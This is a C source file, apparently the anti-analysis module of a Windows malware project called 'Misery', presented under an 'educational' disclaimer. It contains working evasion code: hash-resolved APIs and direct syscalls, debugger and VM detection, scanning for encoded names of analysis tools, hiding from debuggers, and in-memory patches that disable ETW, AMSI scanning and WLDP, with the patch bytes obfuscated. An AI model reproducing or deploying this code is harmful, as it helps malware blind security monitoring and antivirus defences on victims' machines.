/*Author: Jahanzaib Ashraf Mir
Kashmir
CSE GRAD W/S in Cybersecurity
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

This educational script and software is designed
strictly for academic research and defensive analysis.
No part of this script may be reproduced, published, distributed, modified,
sold, rebranded, or executed on any unauthorized systems, networks, or servers,
by any means or in any form, without prior written permission of the copyright owner.

Unauthorized use, deployment, or duplication is strictly prohibited and may result
in severe legal action under applicable copyright and computer crime statutes.

THIS SOFTWARE IS PROVIDED "AS IS" FOR EDUCATIONAL PURPOSES ONLY.
The author assumes zero liability and no responsibility for any misuse, damage,
data loss, or illegal activity resulting from the execution of this code.
Execution against non-consenting target systems is strictly illegal.*/

#include "defense.h"
#include "misery_config.h"
#include "ncrypt/resolver.h"
#include "ncrypt/syscall.h"
#include "ncrypt/strenc.h"
#include <windows.h>
#include <tlhelp32.h>
#include <ctype.h>
#include <setjmp.h>
#include <string.h>


typedef NTSTATUS (NTAPI *tNtQueryInformationProcess)(
    HANDLE, ULONG, PVOID, ULONG, PULONG);
typedef NTSTATUS (NTAPI *tNtSetInformationProcess)(
    HANDLE, ULONG, PVOID, ULONG);
typedef NTSTATUS (NTAPI *tNtProtectVirtualMemory)(
    HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
typedef NTSTATUS (NTAPI *tNtClose)(HANDLE);

typedef HANDLE (WINAPI *tCreateToolhelp32Snapshot)(DWORD, DWORD);
typedef BOOL   (WINAPI *tProcess32First)(HANDLE, LPPROCESSENTRY32);
typedef BOOL   (WINAPI *tProcess32Next)(HANDLE, LPPROCESSENTRY32);
typedef PVOID  (WINAPI *tAddVeh)(ULONG, PVOID);
typedef ULONG  (WINAPI *tRemoveVeh)(PVOID);


#define DF_CURRENT_PROCESS ((HANDLE)(LONG_PTR)-1)

#define DF_PICK(hash, sysc_fn, type) \
    (SyscIsAvailable(hash) ? (type)(void *)(sysc_fn) \
                           : (type)(void *)RslrResolve(H_MOD_NTDLL, hash))

static FARPROC DfResolveK32(DWORD funcHash) {
    FARPROC p = RslrResolve(H_MOD_KERNEL32, funcHash);
    if (!p) p = RslrResolve(H_MOD_KERNELBASE, funcHash);
    return p;
}


static CRITICAL_SECTION g_seh_lock;
static volatile LONG    g_seh_lock_init = 0;
static jmp_buf          g_seh_jmp;
static volatile bool    g_seh_armed = false;

static void DfEnsureLockInit(void) {
    if (InterlockedCompareExchange(&g_seh_lock_init, 1, 0) == 0)
        InitializeCriticalSection(&g_seh_lock);
}

static LONG WINAPI DefenseSehHandler(PEXCEPTION_POINTERS pExceptionInfo) {
    if (pExceptionInfo->ExceptionRecord->ExceptionCode == EXCEPTION_ACCESS_VIOLATION &&
        g_seh_armed) {
        g_seh_armed = false;
        longjmp(g_seh_jmp, 1);
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

static int g_defense_last_error = 0;


static DWORD DfBuildRetPatch(BYTE *out) {
    DWORD v = GetTickCount() % 2;
    if (v == 0) {
        out[0] = 0xA3 + 0x20;
        return 1;
    }
    out[0] = 0xA2 + 0x20;
    out[1] = 0x00;
    out[2] = 0x00;
    return 3;
}

static DWORD DfBuildRetZeroPatch(BYTE *out) {
    DWORD v = GetTickCount() % 4;
    switch (v) {
        case 0:
            out[0] = 0x20 + 0x11; out[1] = 0x80 + 0x40; out[2] = 0xB3 + 0x10;
            return 3;
        case 1:
            out[0] = 0x19 + 0x10; out[1] = 0x80 + 0x40; out[2] = 0xB3 + 0x10;
            return 3;
        case 2:
            out[0] = 0x23 + 0x10; out[1] = 0x80 + 0x40; out[2] = 0xB3 + 0x10;
            return 3;
        default:
            out[0] = 0x5A + 0x10; out[1] = 0x00; out[2] = 0x48 + 0x10; out[3] = 0xB3 + 0x10;
            return 4;
    }
}


typedef enum {
    DF_MATCH_EXACT,
    DF_MATCH_SUBSTRING
} DF_MATCH_MODE;

typedef struct {
    const BYTE *enc;
    BYTE        len;
} DF_PROC_ENTRY;

static bool DfScanProcesses(const DF_PROC_ENTRY *list, int count,
                            DF_MATCH_MODE mode, const char *tag) {
    tCreateToolhelp32Snapshot pSnap  = (tCreateToolhelp32Snapshot)(void *)DfResolveK32(H_FN_CREATETOOLHELP32SNAPSHOT);
    tProcess32First           pFirst = (tProcess32First)(void *)DfResolveK32(H_FN_PROCESS32FIRST);
    tProcess32Next            pNext  = (tProcess32Next)(void *)DfResolveK32(H_FN_PROCESS32NEXT);
    tNtClose                  pClose = DF_PICK(H_FN_NTCLOSE, SyscNtClose, tNtClose);

    if (!pSnap || !pFirst || !pNext || !pClose) {
        MiseryLog(MISERY_LOG_WARN, "%s: Failed to resolve Toolhelp functions", tag);
        return false;
    }

    HANDLE hSnap = pSnap(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) {
        g_defense_last_error = GetLastError();
        MiseryLog(MISERY_LOG_WARN, "%s: Snapshot failed (err: %d)", tag, g_defense_last_error);
        return false;
    }

    PROCESSENTRY32 pe;
    memset(&pe, 0, sizeof(pe));
    pe.dwSize = sizeof(PROCESSENTRY32);

    bool found = false;
    int  hits  = 0;

    if (pFirst(hSnap, &pe)) {
        do {
            char lower_name[256];
            strncpy(lower_name, pe.szExeFile, sizeof(lower_name) - 1);
            lower_name[sizeof(lower_name) - 1] = '\0';
            if (mode == DF_MATCH_SUBSTRING) {
                for (int i = 0; lower_name[i]; i++)
                    lower_name[i] = (char)tolower((unsigned char)lower_name[i]);
            }

            for (int i = 0; i < count; i++) {
                char decoded[32];
                SeDec(decoded, list[i].enc, list[i].len);

                bool matched = false;
                if (mode == DF_MATCH_EXACT)
                    matched = (_stricmp(pe.szExeFile, decoded) == 0);
                else
                    matched = (strstr(lower_name, decoded) != NULL);

                SecureZeroMemory(decoded, sizeof(decoded));

                if (matched) {
                    MiseryLog(MISERY_LOG_WARN, "%s: Found [%s] (PID: %lu)",
                        tag, pe.szExeFile, pe.th32ProcessID);
                    found = true;
                    hits++;
                    break;
                }
            }

            if (found && mode == DF_MATCH_SUBSTRING) break;
        } while (pNext(hSnap, &pe));
    }

    pClose(hSnap);

    if (found)
        MiseryLog(MISERY_LOG_WARN, "%s: Detected %d match(es)", tag, hits);
    else
        MiseryLog(MISERY_LOG_INFO, "%s: Environment clean", tag);

    return found;
}


static const BYTE df_tool0[] = { 0xD7, 0x49, 0xAD, 0x3B, 0xCA, 0x54, 0xAC, 0x76, 0xC2, 0x43, 0xA7 };
static const BYTE df_tool1[] = { 0xD7, 0x49, 0xAD, 0x3B, 0xCA, 0x54, 0xAC, 0x6E, 0x93, 0x15, 0xA7, 0x20, 0xC2 };
static const BYTE df_tool2[] = { 0xD7, 0x49, 0xAD, 0x3B, 0xC2, 0x43, 0xB2, 0x76, 0xC2, 0x43, 0xA7 };
static const BYTE df_tool3[] = { 0xD7, 0x49, 0xAD, 0x3B, 0xC2, 0x43, 0xB2, 0x6E, 0x93, 0x15, 0xA7, 0x20, 0xC2 };
static const BYTE df_tool4[] = { 0xD0, 0x52, 0xB0, 0x3D, 0xD4, 0x53, 0xA3, 0x2A, 0xCC, 0x15, 0xA7, 0x20, 0xC2 };
static const BYTE df_tool5[] = { 0xDF, 0x0D, 0xF6, 0x3C, 0xC5, 0x5C, 0xEC, 0x3D, 0xDF, 0x5E };
static const BYTE df_tool6[] = { 0xDF, 0x08, 0xF0, 0x3C, 0xC5, 0x5C, 0xEC, 0x3D, 0xDF, 0x5E };
static const BYTE df_tool7[] = { 0xCE, 0x5F, 0xA3, 0x76, 0xC2, 0x43, 0xA7 };
static const BYTE df_tool8[] = { 0xCE, 0x5F, 0xA3, 0x6E, 0x93, 0x15, 0xA7, 0x20, 0xC2 };
static const BYTE df_tool9[] = { 0xC8, 0x57, 0xAE, 0x21, 0xC3, 0x59, 0xA5, 0x76, 0xC2, 0x43, 0xA7 };
static const BYTE df_tool10[] = { 0xD0, 0x52, 0xAC, 0x3C, 0xC5, 0x5C, 0xEC, 0x3D, 0xDF, 0x5E };
static const BYTE df_tool11[] = { 0xD7, 0x49, 0xAD, 0x3B, 0xC2, 0x48, 0xB1, 0x30, 0xC6, 0x58, 0xA9, 0x3D, 0xD5, 0x15, 0xA7, 0x20, 0xC2 };
static const BYTE df_tool12[] = { 0xC6, 0x4B, 0xAB, 0x35, 0xC8, 0x55, 0xAB, 0x2C, 0xC8, 0x49, 0xEC, 0x3D, 0xDF, 0x5E };
static const BYTE df_tool13[] = { 0xC6, 0x4E, 0xB6, 0x37, 0xD5, 0x4E, 0xAC, 0x2B, 0x89, 0x5E, 0xBA, 0x3D };
static const BYTE df_tool14[] = { 0xC6, 0x4E, 0xB6, 0x37, 0xD5, 0x4E, 0xAC, 0x2B, 0x91, 0x0F, 0xEC, 0x3D, 0xDF, 0x5E };
static const BYTE df_tool15[] = { 0xD1, 0x56, 0xB6, 0x37, 0xC8, 0x57, 0xB1, 0x3C, 0x89, 0x5E, 0xBA, 0x3D };
static const BYTE df_tool16[] = { 0xD1, 0x59, 0xAD, 0x20, 0xD4, 0x5E, 0xB0, 0x2E, 0xCE, 0x58, 0xA7, 0x76, 0xC2, 0x43, 0xA7 };
static const BYTE df_tool17[] = { 0xD1, 0x59, 0xAD, 0x20, 0xD3, 0x49, 0xA3, 0x21, 0x89, 0x5E, 0xBA, 0x3D };
static const BYTE df_tool18[] = { 0xD1, 0x56, 0xB5, 0x39, 0xD5, 0x5E, 0xEF, 0x2C, 0xD5, 0x5A, 0xBB, 0x76, 0xC2, 0x43, 0xA7 };
static const BYTE df_tool19[] = { 0xD6, 0x5E, 0xAF, 0x2D, 0x8A, 0x5C, 0xA3, 0x76, 0xC2, 0x43, 0xA7 };

static const BYTE df_vm0[] = { 0xD1, 0x56, 0xB5, 0x39, 0xD5, 0x5E };
static const BYTE df_vm1[] = { 0xD1, 0x59, 0xAD, 0x20 };
static const BYTE df_vm2[] = { 0xD6, 0x5E, 0xAF, 0x2D };
static const BYTE df_vm3[] = { 0xDF, 0x5E, 0xAC };
static const BYTE df_vm4[] = { 0xD1, 0x56, 0xB6, 0x37, 0xC8, 0x57, 0xB1, 0x3C };
static const BYTE df_vm5[] = { 0xD1, 0x59, 0xAD, 0x20, 0xD4, 0x5E, 0xB0, 0x2E, 0xCE, 0x58, 0xA7 };
static const BYTE df_vm6[] = { 0xD6, 0x5E, 0xAF, 0x2D, 0x8A, 0x5C, 0xA3 };


bool DefenseCheckDebugger(void) {
    tNtQueryInformationProcess pQuery = DF_PICK(
        H_FN_NTQUERYINFORMATIONPROCESS,
        SyscNtQueryInformationProcess,
        tNtQueryInformationProcess);

    if (!pQuery) {
        MiseryLog(MISERY_LOG_WARN, "DefenseCheckDebugger: NtQueryInformationProcess not resolved");
        return false;
    }

    DWORD_PTR pbi = 0;
    ULONG len = 0;
    NTSTATUS status = pQuery(DF_CURRENT_PROCESS, 0x7, &pbi, sizeof(pbi), &len);

    bool is_debugged = (status == 0 && pbi != 0);
    if (is_debugged) {
        MiseryLog(MISERY_LOG_WARN, "DefenseCheckDebugger: Debugger detected!");
        return true;
    }

    MiseryLog(MISERY_LOG_INFO, "DefenseCheckDebugger: Environment clean");
    return false;
}


bool DefenseDetectAnalysisTools(void) {
    static const DF_PROC_ENTRY badProcs[] = {
        { df_tool0,  sizeof(df_tool0)  }, { df_tool1,  sizeof(df_tool1)  },
        { df_tool2,  sizeof(df_tool2)  }, { df_tool3,  sizeof(df_tool3)  },
        { df_tool4,  sizeof(df_tool4)  }, { df_tool5,  sizeof(df_tool5)  },
        { df_tool6,  sizeof(df_tool6)  }, { df_tool7,  sizeof(df_tool7)  },
        { df_tool8,  sizeof(df_tool8)  }, { df_tool9,  sizeof(df_tool9)  },
        { df_tool10, sizeof(df_tool10) }, { df_tool11, sizeof(df_tool11) },
        { df_tool12, sizeof(df_tool12) }, { df_tool13, sizeof(df_tool13) },
        { df_tool14, sizeof(df_tool14) }, { df_tool15, sizeof(df_tool15) },
        { df_tool16, sizeof(df_tool16) }, { df_tool17, sizeof(df_tool17) },
        { df_tool18, sizeof(df_tool18) }, { df_tool19, sizeof(df_tool19) },
    };

    return DfScanProcesses(badProcs, (int)(sizeof(badProcs) / sizeof(badProcs[0])),
                           DF_MATCH_EXACT, "DefenseDetectAnalysisTools");
}


bool DefenseDetectVirtualMachine(void) {
    static const DF_PROC_ENTRY vmProcs[] = {
        { df_vm0, sizeof(df_vm0) }, { df_vm1, sizeof(df_vm1) },
        { df_vm2, sizeof(df_vm2) }, { df_vm3, sizeof(df_vm3) },
        { df_vm4, sizeof(df_vm4) }, { df_vm5, sizeof(df_vm5) },
        { df_vm6, sizeof(df_vm6) },
    };

    return DfScanProcesses(vmProcs, (int)(sizeof(vmProcs) / sizeof(vmProcs[0])),
                           DF_MATCH_SUBSTRING, "DefenseDetectVirtualMachine");
}


static bool DfPatchMemory(FARPROC target, const BYTE *patch, SIZE_T patchLen,
                          const char *tag) {
    DfEnsureLockInit();

    tNtProtectVirtualMemory pProtect = DF_PICK(
        H_FN_NTPROTECTVIRTUALMEMORY, SyscNtProtectVirtualMemory, tNtProtectVirtualMemory);
    tAddVeh    pAddVeh    = (tAddVeh)(void *)DfResolveK32(H_FN_ADDVECTOREDEXCEPTIONHANDLER);
    tRemoveVeh pRemoveVeh = (tRemoveVeh)(void *)DfResolveK32(H_FN_REMOVEVECTOREDEXCEPTIONHANDLER);

    if (!pProtect || !pAddVeh || !pRemoveVeh) {
        g_defense_last_error = -1;
        MiseryLog(MISERY_LOG_WARN, "%s: Failed to resolve protection functions", tag);
        return false;
    }

    PVOID  protBase = (PVOID)target;
    SIZE_T protSize = patchLen;
    ULONG  oldProt  = 0;
    NTSTATUS st = pProtect(DF_CURRENT_PROCESS, &protBase, &protSize,
                           PAGE_READWRITE, &oldProt);
    if (st != 0) {
        g_defense_last_error = (int)st;
        MiseryLog(MISERY_LOG_WARN, "%s: NtProtectVirtualMemory failed (0x%08lX)", tag, st);
        return false;
    }

    EnterCriticalSection(&g_seh_lock);

    PVOID vehHandle = pAddVeh(1, (PVOID)DefenseSehHandler);
    if (!vehHandle) {
        LeaveCriticalSection(&g_seh_lock);
        pProtect(DF_CURRENT_PROCESS, &protBase, &protSize, oldProt, &oldProt);
        g_defense_last_error = -2;
        MiseryLog(MISERY_LOG_WARN, "%s: AddVectoredExceptionHandler failed", tag);
        return false;
    }

    bool ok = false;
    if (setjmp(g_seh_jmp) == 0) {
        g_seh_armed = true;
        memcpy((void *)target, patch, patchLen);
        g_seh_armed = false;
        ok = true;
    } else {
        g_seh_armed = false;
        g_defense_last_error = -3;
        MiseryLog(MISERY_LOG_WARN, "%s: Exception during patch write", tag);
    }

    pRemoveVeh(vehHandle);
    LeaveCriticalSection(&g_seh_lock);
    pProtect(DF_CURRENT_PROCESS, &protBase, &protSize, oldProt, &oldProt);

    if (ok)
        MiseryLog(MISERY_LOG_INFO, "%s: Success", tag);

    return ok;
}


/* SeDec-encoded "amsi.dll" */
static const BYTE df_amsi_dll[] = { 0xC6, 0x56, 0xB1, 0x31, 0x89, 0x5F, 0xAE, 0x34 };

bool DefensePatchETW(void) {
    bool ok = true;

    FARPROC pEtw = RslrResolve(H_MOD_NTDLL, H_FN_ETWEVENTWRITE);
    if (pEtw) {
        BYTE patch[4];
        DWORD patchLen = DfBuildRetPatch(patch);
        if (!DfPatchMemory(pEtw, patch, patchLen, "PatchETW:Write"))
            ok = false;
        SecureZeroMemory(patch, sizeof(patch));
    } else {
        ok = false;
    }

    FARPROC pNtTrace = RslrResolve(H_MOD_NTDLL, H_FN_NTTRACEEVENT);
    if (pNtTrace) {
        BYTE patch[4];
        DWORD patchLen = DfBuildRetPatch(patch);
        if (!DfPatchMemory(pNtTrace, patch, patchLen, "PatchETW:NtTrace"))
            MiseryLog(MISERY_LOG_WARN, "NtTraceEvent patch failed");
        SecureZeroMemory(patch, sizeof(patch));
    }

    return ok;
}


bool DefensePatchAMSI(void) {
    char dllName[16];
    SeDec(dllName, df_amsi_dll, sizeof(df_amsi_dll));

    WCHAR wDllName[16];
    for (int i = 0; i < 16 && dllName[i]; i++) {
        wDllName[i] = (WCHAR)dllName[i];
        if (!dllName[i]) break;
    }
    wDllName[sizeof(df_amsi_dll)] = 0;
    SecureZeroMemory(dllName, sizeof(dllName));

    HMODULE hAmsi = RslrLoadModule(wDllName);
    SecureZeroMemory(wDllName, sizeof(wDllName));
    if (!hAmsi) {
        MiseryLog(MISERY_LOG_WARN, "DefensePatchAMSI: Module not found");
        return false;
    }

    FARPROC pAmsiScanBuffer = RslrResolve(H_MOD_AMSI, H_FN_AMSISCANBUFFER);
    if (!pAmsiScanBuffer) {
        MiseryLog(MISERY_LOG_WARN, "DefensePatchAMSI: Target function not resolved");
        return false;
    }

    BYTE patch[4];
    DWORD patchLen = DfBuildRetZeroPatch(patch);
    bool result = DfPatchMemory(pAmsiScanBuffer, patch, patchLen, "DefensePatchAMSI");
    SecureZeroMemory(patch, sizeof(patch));
    return result;
}


bool DefensePatchWLDP(void) {
    FARPROC pWldpFunc = RslrResolve(H_MOD_WLDP, H_FN_WLDPISCLASSINAPPROVEDLIST);
    if (!pWldpFunc) {
        MiseryLog(MISERY_LOG_WARN, "DefensePatchWLDP: Target not loaded or function not found");
        return false;
    }

    BYTE patch[4];
    DWORD patchLen = DfBuildRetZeroPatch(patch);
    bool result = DfPatchMemory(pWldpFunc, patch, patchLen, "DefensePatchWLDP");
    SecureZeroMemory(patch, sizeof(patch));
    return result;
}


bool DefenseHideFromDebugger(void) {
    tNtSetInformationProcess pNtSetInfo = DF_PICK(
        H_FN_NTSETINFORMATIONPROCESS,
        SyscNtSetInformationProcess,
        tNtSetInformationProcess);

    if (!pNtSetInfo) {
        MiseryLog(MISERY_LOG_WARN, "DefenseHideFromDebugger: NtSetInformationProcess not resolved");
        return false;
    }

    DWORD hide = 1;
    NTSTATUS status = pNtSetInfo(DF_CURRENT_PROCESS, 0x11, &hide, sizeof(hide));

    if (status != 0) {
        g_defense_last_error = (int)status;
        MiseryLog(MISERY_LOG_WARN, "DefenseHideFromDebugger: NtSetInformationProcess failed (0x%08lX)", status);
        return false;
    }

    MiseryLog(MISERY_LOG_INFO, "DefenseHideFromDebugger: Success");
    return true;
}


void DefenseResetSecurityChecks(void) {
    g_defense_last_error = 0;
}

int DefenseGetLastError(void) {
    return g_defense_last_error;
}
